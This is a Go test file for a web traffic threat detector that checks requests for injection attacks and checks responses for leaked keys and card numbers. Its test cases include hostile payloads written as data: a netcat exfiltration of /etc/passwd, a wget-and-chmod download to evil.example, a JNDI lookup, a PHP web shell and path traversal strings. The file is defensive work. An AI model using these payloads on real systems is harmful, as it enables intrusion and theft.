package threatdetect

import (
	"bytes"
	"compress/gzip"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/sofyan48/connector/mod/dynamicproxy/exploits"
)

// inspect sends a request and a response through a Detector and returns the threats
func inspect(t testing.TB, r *http.Request, res *http.Response, exclusions ...Config) []Threat {
	t.Helper()
	config := Config{}
	for _, exclusion := range exclusions {
		config = exclusion
	}
	config.Mode = ModePreview
	threats := []Threat{}
	detector := New(func(threat Threat) { threats = append(threats, threat) }, func(message string, err error) { t.Error(message, err) })
	//Run the jobs here instead of in the workers
	detector.start.Do(func() {})
	r, inspection := detector.Begin(r, "198.51.100.1", config, exploits.CleanSets{})
	if r.Body != nil {
		io.Copy(io.Discard, r.Body)
	}
	if res != nil {
		if hook := ResponseHook(r); hook != nil {
			hook(res)
		}
		io.Copy(io.Discard, res.Body)
		res.Body.Close()
	}
	inspection.Finish()
	for _, queue := range []chan func(){detector.jobs, detector.responseJobs} {
		for len(queue) > 0 {
			(<-queue)()
		}
	}
	return threats
}

func rules(threats []Threat) []string {
	names := []string{}
	for _, threat := range threats {
		names = append(names, threat.Rule)
	}
	return names
}

func response(contentType string, body string) *http.Response {
	return &http.Response{StatusCode: 200, ContentLength: -1, Header: http.Header{"Content-Type": {contentType}}, Body: io.NopCloser(strings.NewReader(body))}
}

func TestRequestThreats(t *testing.T) {
	for _, test := range []struct {
		target, contentType, body string
		want                      string //Empty for a clean request
	}{
		{target: "/?file=../../../../etc/passwd", want: "Local file inclusion"},
		{target: "/?url=http://169.254.169.254/latest/meta-data/", want: "Code injection or SSRF"},
		{target: "/", contentType: "application/json", body: `{"cmd":"; cat /etc/passwd | nc 10.0.0.1 99"}`, want: "Remote command execution"},
		{target: "/", contentType: "application/x-www-form-urlencoded", body: "a=<?php system($_GET['x']); ?>", want: "PHP injection"},
		{target: "/?x=$%7Bjndi:ldap://evil.example/a%7D", want: "Java attack"},
		{target: "/?id=1'+OR+'1'='1", want: "SQL injection"},
		{target: "/?q=<script>alert(1)</script>", want: "Cross-site scripting"},

		{target: "/"},
		{target: "/search?q=sepatu+lari+pria&page=2&sort=price"},
		{target: "/orders", contentType: "application/json", body: `{"name":"Budi O'Neil","address":"Jl. Kaliurang KM 5, No. 10; Sleman","weight":1200,"note":"tolong kirim & hubungi dulu"}`},
	} {
		r := httptest.NewRequest("POST", test.target, strings.NewReader(test.body))
		r.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36")
		if test.contentType != "" {
			r.Header.Set("Content-Type", test.contentType)
		}
		got := inspect(t, r, nil)
		if test.want == "" && len(got) != 0 || test.want != "" && !slices.Contains(rules(got), test.want) {
			t.Errorf("%s %s: got %+v, want %q", test.target, test.body, got, test.want)
		}
		for _, threat := range got {
			if threat.Outgoing || threat.ClientIP != "198.51.100.1" {
				t.Errorf("unexpected details: %+v", threat)
			}
		}
	}
}

func TestResponseLeaks(t *testing.T) {
	const awsKey = "AKIA" + "QWERTYUIOP234567" //In two parts for secret scanners
	pem := "-----BEGIN RSA PRIVATE KEY-----\n" + strings.Repeat("MIIEpAIBAAKCAQEA", 4)
	for _, test := range []struct {
		name, contentType, body string
		want                    string
	}{
		{"mysql", "text/html", "<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version</p>", "SQL error leak"},
		{"directory listing", "text/html", "<html><head><title>Index of /backup</title></head><body><h1>Index of /backup</h1>", "Server information leak"},
		{"private key", "text/plain", pem, "Private key"},
		{"private key in JSON", "application/json", `{"key":"` + strings.ReplaceAll(pem, "\n", `\n`) + `"}`, "Private key"},
		{"unknown file type", "application/octet-stream", pem, "Private key"},
		{"AWS key", "application/json", `{"id":"` + awsKey + `"}`, "AWS access key"},
		{"card", "application/json", `{"card":"4111 1111 1111 1111"}`, "Payment card number"},

		{"page", "text/html", "<html><body><h1>Lacak kiriman</h1><p>Paket sedang dikirim</p></body></html>", ""},
		{"key documentation", "text/html", "Starts with -----BEGIN PRIVATE KEY----- and ends with ...", ""},
		{"presigned URL", "application/json", `{"url":"https://b.s3.amazonaws.com/a?X-Amz-Credential=` + awsKey + `%2F20260101"}`, ""},
		{"upload form", "text/html", `<input name="X-Amz-Credential" value="` + awsKey + `/2026"/>`, ""},
		{"AWS documentation", "text/html", "AKIAIOSFODNN7EXAMPLE", ""},
		{"wrong checksum", "application/json", `{"awb":"4111111111111112"}`, ""},
		{"longer number", "application/json", `{"id":"41111111111111110000","ratio":0.4111111111111111}`, ""},
		{"image", "image/png", pem, ""},
		{"binary", "application/octet-stream", "\x00\x01\x02" + pem, ""},
	} {
		got := inspect(t, httptest.NewRequest("GET", "/", nil), response(test.contentType, test.body))
		if test.want == "" && len(got) != 0 || test.want != "" && !slices.Contains(rules(got), test.want) {
			t.Errorf("%s: got %+v, want %q", test.name, got, test.want)
		}
		for _, threat := range got {
			text := threat.Rule + threat.Detail
			if !threat.Outgoing || strings.Contains(text, "4111") || strings.Contains(text, awsKey) || strings.Contains(text, "MII") {
				t.Errorf("%s: unexpected details: %+v", test.name, threat)
			}
		}
	}
}

func TestCompressedResponse(t *testing.T) {
	const page = "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version"
	var compressed bytes.Buffer
	writer := gzip.NewWriter(&compressed)
	writer.Write([]byte(page))
	writer.Close()
	for encoding, want := range map[string]int{"gzip": 1, "br": 0} {
		res := response("text/html", compressed.String())
		res.Header.Set("Content-Encoding", encoding)
		if got := inspect(t, httptest.NewRequest("GET", "/", nil), res); len(got) != want {
			t.Errorf("%s: got %+v, want %d threats", encoding, got, want)
		}
	}
}

// Copying must not change a body, and has to stop at the limit
func TestCapture(t *testing.T) {
	body := strings.Repeat("0123456789", 100)
	for _, limit := range []int{7, 1000, 5000} {
		calls := 0
		var copied []byte
		c := &capture{ReadCloser: io.NopCloser(strings.NewReader(body)), limit: limit, done: func(b []byte) {
			calls++
			copied = b
		}}
		got, err := io.ReadAll(c)
		c.Close()
		if err != nil || string(got) != body {
			t.Errorf("limit %d: body changed, error %v", limit, err)
		}
		if calls != 1 || string(copied) != body[:min(limit, len(body))] {
			t.Errorf("limit %d: got %d calls and %d bytes", limit, calls, len(copied))
		}
	}
}

// Traffic must never wait for the inspection
func TestFullQueueDropsInspections(t *testing.T) {
	logged := make(chan string, 1)
	detector := New(func(Threat) {}, func(message string, err error) {
		select {
		case logged <- message:
		default:
		}
	})
	release := make(chan struct{})
	finished := make(chan struct{})
	go func() {
		for range 10 * queueLength {
			detector.submit(func() { <-release })
		}
		close(finished)
	}()
	select {
	case <-finished:
	case <-time.After(5 * time.Second):
		t.Fatal("submit blocks")
	}
	close(release)
	select {
	case message := <-logged:
		if !strings.Contains(message, "not inspected") {
			t.Error("unexpected message", message)
		}
	case <-time.After(5 * time.Second):
		t.Error("dropped inspections not reported")
	}
}

func TestPanicInInspection(t *testing.T) {
	failed := make(chan error, 1)
	detector := New(nil, func(message string, err error) { failed <- err })
	detector.submit(func() { panic("bug") })
	if err := <-failed; err == nil {
		t.Error("panic not reported")
	}
}

func TestExclusions(t *testing.T) {
	const page = "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version 4111111111111111"
	for _, test := range []struct {
		name   string
		target string
		config Config
		want   string
	}{
		{"nothing", "/static/a?f=/etc/passwd", Config{}, "Local file inclusion,Remote command execution,SQL error leak,Payment card number"},
		{"path", "/static/a?f=/etc/passwd", Config{ExcludedPaths: []string{"/static/"}}, ""},
		{"other path", "/a?f=/etc/passwd", Config{ExcludedPaths: []string{"/static/"}}, "Local file inclusion,Remote command execution,SQL error leak,Payment card number"},
		{"path that leaves the excluded one", "/static/%2e%2e/a?f=/etc/passwd", Config{ExcludedPaths: []string{"/static/"}}, "Local file inclusion,Remote command execution,SQL error leak,Payment card number"},
		{"secret", "/", Config{ExcludedRules: []string{ruleCard}}, "SQL error leak"},
		{"signature", "/", Config{ExcludedRules: []string{"951230"}}, "Payment card number"},
	} {
		got := strings.Join(rules(inspect(t, httptest.NewRequest("GET", test.target, nil), response("text/html", page), test.config)), ",")
		if got != test.want {
			t.Errorf("%s: got %q, want %q", test.name, got, test.want)
		}
	}
}

func TestConfig(t *testing.T) {
	if (Config{}).Enabled() || !(Config{Mode: ModePreview}).Enabled() || (Config{Mode: "block"}).Enabled() {
		t.Error("wrong mode enabled")
	}
	if (Config{}).Validate() != nil || (Config{Mode: ModePreview}).Validate() != nil || (Config{Mode: "block"}).Validate() == nil {
		t.Error("wrong mode accepted")
	}

	config := Config{ExcludedPaths: []string{" /a ", "", "/a"}, ExcludedRules: []string{"942100", " payment-card"}}.Normalized()
	if err := config.Validate(); err != nil || len(config.ExcludedPaths) != 1 || config.ExcludedRules[1] != ruleCard {
		t.Errorf("got %+v, error %v", config, err)
	}
	for _, invalid := range []Config{
		{ExcludedPaths: []string{"a"}}, {ExcludedPaths: []string{"/a?b"}}, {ExcludedPaths: []string{"/*"}},
		{ExcludedRules: []string{"cards"}}, {ExcludedRules: []string{"94210"}}, {ExcludedPaths: make([]string, maxExclusions+1)},
	} {
		if invalid.Validate() == nil {
			t.Errorf("accepted %+v", invalid)
		}
	}
}

// What the client waits for: copying the body
func BenchmarkCapture(b *testing.B) {
	body := bytes.Repeat([]byte("0123456789abcdef"), 64*1024)
	buffer := make([]byte, 32*1024)
	for _, copied := range []bool{false, true} {
		b.Run(fmt.Sprintf("copied=%v", copied), func(b *testing.B) {
			b.SetBytes(int64(len(body)))
			for b.Loop() {
				var reader io.ReadCloser = io.NopCloser(bytes.NewReader(body))
				if copied {
					reader = &capture{ReadCloser: reader, limit: exploits.MaxInspectedResponseBody}
				}
				for {
					if _, err := reader.Read(buffer); err != nil {
						break
					}
				}
			}
		})
	}
}

// CPU time in the background
func BenchmarkInspectRequest(b *testing.B) {
	r := httptest.NewRequest("POST", "/orders?page=2", nil)
	r.Header.Set("Content-Type", "application/json")
	r.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36")
	for _, size := range []int{0, 1024, 8 * 1024} {
		body := []byte(`{"note":"` + strings.Repeat("kirim paket ", size/12) + `"}`)
		b.Run(fmt.Sprintf("body=%d", size), func(b *testing.B) {
			for b.Loop() {
				exploits.MatchRequestThreats(r, body, exploits.CleanSets{})
			}
		})
	}
}

func BenchmarkInspectResponse(b *testing.B) {
	for _, size := range []int{4 * 1024, 64 * 1024} {
		text := []byte(strings.Repeat("<li class=\"row\">Paket 12345 dikirim ke Sleman</li>\n", size/52))
		b.Run(fmt.Sprintf("body=%d", size), func(b *testing.B) {
			for i := 0; b.Loop(); i++ {
				//A response that was inspected before is not inspected again
				page := fmt.Appendf(nil, "%s%d", text, i)
				exploits.MatchResponseLeaks(200, page)
				findSecrets(page)
			}
		})
	}
}

// The part of a body before the limit has to be inspected, although it is not valid JSON or XML then
func TestTruncatedBody(t *testing.T) {
	padding := strings.Repeat("kirim paket ", 1000)
	for contentType, body := range map[string]string{
		"application/json":                  `{"q":"1' OR '1'='1","note":"` + padding + `"}`,
		"application/xml":                   `<a><q>1' OR '1'='1</q><note>` + padding + `</note></a>`,
		"application/x-www-form-urlencoded": `q=1'+OR+'1'='1&note=` + padding,
	} {
		r := httptest.NewRequest("POST", "/", strings.NewReader(body))
		r.Header.Set("Content-Type", contentType)
		if got := rules(inspect(t, r, nil)); !slices.Contains(got, "SQL injection") {
			t.Errorf("%s: got %v", contentType, got)
		}
	}
}

// Only clear attacks may ban a client, normal text must not
func TestBanAttackers(t *testing.T) {
	for value, want := range map[string]bool{
		"127.0.0.1; wget http://evil.example/x.sh -O /tmp/x; chmod +x /tmp/x": true,
		"../../../../etc/passwd":                               true,
		"1' UNION SELECT username,password FROM users-- -":     true,
		`<?php system($_GET["c"]); ?>`:                         true,
		"${jndi:ldap://evil.example/a}":                        true,
		"O'Reilly and sons":                                    false,
		"SELECT name FROM users WHERE id = 1":                  false,
		"/etc/nginx/nginx.conf":                                false,
		"how do I use <?php echo $x; ?> in a template":         false,
		`<p>Hi <a href="https://x.y" onclick="go()">x</a>`:     false,
		"0 5 * * * /usr/bin/python3 /opt/run.py >> /var/log/x": false,
	} {
		request := func() *http.Request { return httptest.NewRequest("GET", "/?q="+url.QueryEscape(value), nil) }
		banned := func(config Config) bool {
			return slices.ContainsFunc(inspect(t, request(), nil, config), func(threat Threat) bool { return threat.Ban })
		}
		if got := banned(Config{BanAttackers: true}); got != want {
			t.Errorf("%s: ban %v, want %v", value, got, want)
		}
		if banned(Config{}) {
			t.Errorf("%s: banned although it is off", value)
		}
	}
	//An excluded rule does not count
	excluded := Config{BanAttackers: true, ExcludedRules: []string{"930100", "930110"}}
	for _, threat := range inspect(t, httptest.NewRequest("GET", "/?f=../../../../etc/passwd", nil), nil, excluded) {
		if threat.Ban {
			t.Errorf("banned by excluded rules: %+v", threat)
		}
	}
	leak := "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version"
	for _, threat := range inspect(t, httptest.NewRequest("GET", "/", nil), response("text/html", leak), Config{BanAttackers: true}) {
		if threat.Ban {
			t.Errorf("banned for a response: %+v", threat)
		}
	}
}

// Large responses are slow to inspect, this must not let an attack pass unnoticed
func TestResponsesDoNotDisplaceRequests(t *testing.T) {
	detector := New(func(Threat) {}, func(string, error) {})
	detector.reported.Store(time.Now().UnixNano()) //A report would reset the counters
	release := make(chan struct{})
	for range 10 * responseQueueLength {
		detector.submitResponse(func() { <-release })
	}
	const requests = queueLength / 2
	inspected := make(chan struct{}, requests)
	for range requests {
		detector.submit(func() { inspected <- struct{}{} })
	}
	if detector.dropped.Load() != 0 || detector.droppedResponses.Load() == 0 {
		t.Errorf("dropped %d requests and %d responses", detector.dropped.Load(), detector.droppedResponses.Load())
	}
	close(release)
	for range requests {
		select {
		case <-inspected:
		case <-time.After(5 * time.Second):
			t.Fatal("request not inspected")
		}
	}
}
